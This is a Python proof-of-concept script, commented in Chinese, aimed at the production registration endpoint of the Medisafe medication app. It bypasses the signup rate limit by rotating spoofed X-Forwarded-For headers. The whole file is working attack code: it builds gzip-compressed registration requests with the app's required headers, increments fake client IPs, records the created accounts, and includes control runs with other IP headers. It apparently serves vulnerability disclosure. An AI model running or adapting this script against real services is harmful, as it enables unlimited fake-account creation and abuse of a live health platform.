#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
medisafe_v3_register_xff_rotate.py

Medisafe 生产 v3 匿名注册端点 POST https://api.medisafeproject.com/api/v3/user
限速桶按客户端可控的 X-Forwarded-For 字符串分桶（每值约 4-5 个账号），
每换一个新 XFF 即获得全新配额 —— 可无限批量建号。

判据：
  200 + token.accessToken      -> 建号成功
  400 / 11B "Locked User"      -> 该 XFF 桶已耗尽（或真实出口桶已满）

用法：
  # 递增 XFF，10 发（核心绕过证明）
  python medisafe_v3_register_xff_rotate.py --count 10 --start-xff 10.9.9.1 --delay 1.4

  # 固定同一 XFF 连发，看分桶粒度（前 4 发 200，第 5 发 Locked）
  python medisafe_v3_register_xff_rotate.py --count 5 --fixed-xff 1.2.3.4 --delay 1.4

  # 阴性对照：不带任何客户端 IP 头（预期 Locked）
  python medisafe_v3_register_xff_rotate.py --count 3 --headers none --delay 1.4

  # 换用其他候选头做对照（预期同样不生效）
  python medisafe_v3_register_xff_rotate.py --count 3 --headers cf --delay 1.4

注意：
  * 请求体必须 gzip 压缩 + Content-Encoding: gzip；
  * 必须带 Installation-Id 与 X-Operation-Execution-Timestamp；
  * 有 TUN/fake-IP/全局代理时 trust_env=False 是硬要求，否则 XFF 会被本地代理改写；
  * 每个 XFF 桶只有 4-5 个额度，务必记账，勿用真实用户 IP 段。
"""
import argparse
import gzip
import json
import random
import string
import sys
import time
import uuid

import requests

BASE = "https://api.medisafeproject.com"
REG_PATH = "/api/v3/user"
UA = "Medisafe/20880/9.52.1 (Android 13 Pixel 7) {en_US US}"

# 五种客户端 IP 头，用于对照实验
HEADER_MODES = ["xff", "cf", "real", "forwarded", "none"]


def rand_email(prefix="probe"):
    tail = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    return "%s%s@example.com" % (prefix, tail)


def build_body(email):
    payload = {
        "fname": "Probe",
        "lname": "User",
        "account": email,
        "phone": "",
        "password": "Pr0be!" + uuid.uuid4().hex[:10],
        "installationId": str(uuid.uuid4()),
    }
    return gzip.compress(json.dumps(payload, separators=(",", ":")).encode("utf-8"))


def build_headers(mode, xff):
    install_id = str(uuid.uuid4())
    h = {
        "Content-Type": "application/json",
        "Content-Encoding": "gzip",
        "Installation-Id": install_id,
        "X-Operation-Execution-Timestamp": str(int(time.time() * 1000)),
        "User-Agent": UA,
        "Accept": "*/*",
    }
    if mode == "xff" and xff:
        h["X-Forwarded-For"] = xff
    elif mode == "cf" and xff:
        h["CF-Connecting-IP"] = xff
    elif mode == "real" and xff:
        h["X-Real-IP"] = xff
    elif mode == "forwarded" and xff:
        h["Forwarded"] = "for=%s" % xff
    # mode == "none": 不加任何客户端 IP 头
    return h


def next_xff(start, i):
    """把 start 的最后一个八位组 +i（够用即可）。"""
    parts = start.split(".")
    if len(parts) != 4:
        raise SystemExit("--start-xff 需为 a.b.c.d 形式")
    last = int(parts[-1]) + i
    parts[-1] = str(last)
    return ".".join(parts)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--count", type=int, default=10)
    ap.add_argument("--start-xff", default="10.9.9.1", help="递增模式的起始 XFF")
    ap.add_argument("--fixed-xff", default=None, help="固定 XFF（分桶粒度对照）")
    ap.add_argument("--headers", default="xff", choices=HEADER_MODES,
                    help="xff=核心绕过；cf/real/forwarded/none=对照")
    ap.add_argument("--delay", type=float, default=1.4)
    ap.add_argument("--timeout", type=float, default=25.0)
    ap.add_argument("--out", default="reg_batch.jsonl")
    a = ap.parse_args()

    S = requests.Session()
    S.trust_env = False  # 必须：避免本地代理改写 XFF

    ok, locked, other = 0, 0, 0
    fout = open(a.out, "a", encoding="utf-8")

    for i in range(a.count):
        if a.fixed_xff:
            xff = a.fixed_xff
        else:
            xff = next_xff(a.start_xff, i)

        email = rand_email()
        body = build_body(email)
        h = build_headers(a.headers, xff)

        try:
            r = S.post(BASE + REG_PATH, headers=h, data=body, timeout=a.timeout)
        except Exception as e:
            print("[!] %d/%d 网络异常: %s" % (i + 1, a.count, type(e).__name__))
            time.sleep(a.delay)
            continue

        text = r.text or ""
        uid = None
        if r.status_code == 200:
            try:
                uid = (r.json().get("user") or {}).get("id")
            except Exception:
                pass
        rec = {
            "i": i + 1,
            "header_mode": a.headers,
            "xff": (h.get("X-Forwarded-For") or h.get("CF-Connecting-IP")
                    or h.get("X-Real-IP") or h.get("Forwarded") or "-"),
            "status": r.status_code,
            "len": len(r.content),
            "uid": uid,
            "account": email,
            "body_head": text[:120],
        }
        fout.write(json.dumps(rec, ensure_ascii=False) + "\n")
        fout.flush()

        if r.status_code == 200 and uid:
            ok += 1
            print("[+] %d/%d %-9s xff=%-12s uid=%s" % (i + 1, a.count, a.headers, rec["xff"], uid))
        elif r.status_code == 400 and text.strip() == "Locked User":
            locked += 1
            print("[-] %d/%d %-9s xff=%-12s -> 400 len=%d :: Locked User"
                  % (i + 1, a.count, a.headers, rec["xff"], len(r.content)))
        else:
            other += 1
            print("[?] %d/%d %-9s xff=%-12s -> %d len=%d :: %s"
                  % (i + 1, a.count, a.headers, rec["xff"], r.status_code,
                     len(r.content), text.strip()[:60]))

        time.sleep(a.delay)

    fout.close()
    print("-" * 60)
    print("summary: ok=%d locked=%d other=%d -> %s" % (ok, locked, other, a.out))
    print("判定：header_mode=xff 且 ok==count  -> XFF 分桶绕过成立")
    print("      header_mode=none/cf/real/forwarded 且 locked 为主 -> 其余头不被采信")


if __name__ == "__main__":
    main()